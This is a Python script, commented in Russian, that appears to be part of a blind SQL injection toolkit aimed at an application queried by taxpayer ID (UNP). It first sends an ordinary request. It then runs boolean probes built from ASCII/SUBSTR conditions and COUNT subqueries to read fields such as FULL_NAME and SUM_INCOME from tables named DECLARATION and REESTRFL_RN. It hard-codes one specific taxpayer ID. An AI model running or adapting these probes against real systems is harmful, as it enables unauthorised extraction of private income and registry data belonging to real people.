"""Что приложение отдаёт по найденному субъекту и какие поля читаются.

Проверяется: обычный (без инъекции) запрос приложения по УНП — что именно
приходит в ответе; затем слепым каналом читаются поля строки таблицы
деклараций в разной форме ссылки (с именем таблицы и без него).
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, request  # noqa: E402
from inventory import truth  # noqa: E402

UNP = '100682474'


def plain_request(unp):
    """Обычный запрос приложения по УНП, без инъекции."""
    frame = build_frame('Тест Тест Тест', unp)
    st, data, elapsed = request(frame, timeout=60)
    return st, data.decode('utf8', 'replace'), elapsed


def blind(cond):
    """Слепой оракул: True/False по условию."""
    try:
        return truth(cond)
    except ValueError as exc:
        return 'не влезает: %s' % exc


def main():
    st, text, elapsed = plain_request(UNP)
    print('обычный запрос: статус=%s %.2fs байт=%d' % (st, elapsed, len(text)))
    print('тело ответа: %r' % text[:1200])
    print()

    print('слепые пробы (истина = условие выполнимо):')
    probes = [
        ("строка есть по УНП", "UNP='%s'" % UNP),
        ("имя в области запроса", "UNP='%s' AND ASCII(SUBSTR(FULL_NAME,1)) BETWEEN 1 AND 255" % UNP),
        ("имя с указанием таблицы", "UNP='%s' AND ASCII(SUBSTR(REESTRFL_RN.FULL_NAME,1)) BETWEEN 1 AND 255" % UNP),
        ("декларация по имени таблицы", "ASCII(SUBSTR(DECLARATION.UNP,1)) BETWEEN 1 AND 255"),
        ("любое поле декларации без имени таблицы", "ASCII(SUBSTR(SUM_INCOME,1)) BETWEEN 1 AND 255"),
        ("счётчик по декларации", "(SELECT COUNT(*) FROM DECLARATION WHERE UNP='%s') BETWEEN 1 AND 999999" % UNP),
        ("счётчик по реестру", "(SELECT COUNT(*) FROM REESTRFL_RN WHERE UNP='%s') BETWEEN 1 AND 999999" % UNP),
    ]
    for label, cond in probes:
        print('  %-42s %s' % (label, blind(cond)), flush=True)

    print()
    print('ответ обычного запроса целиком:')
    print(json.dumps(text, ensure_ascii=False)[:1500])


if __name__ == '__main__':
    main()
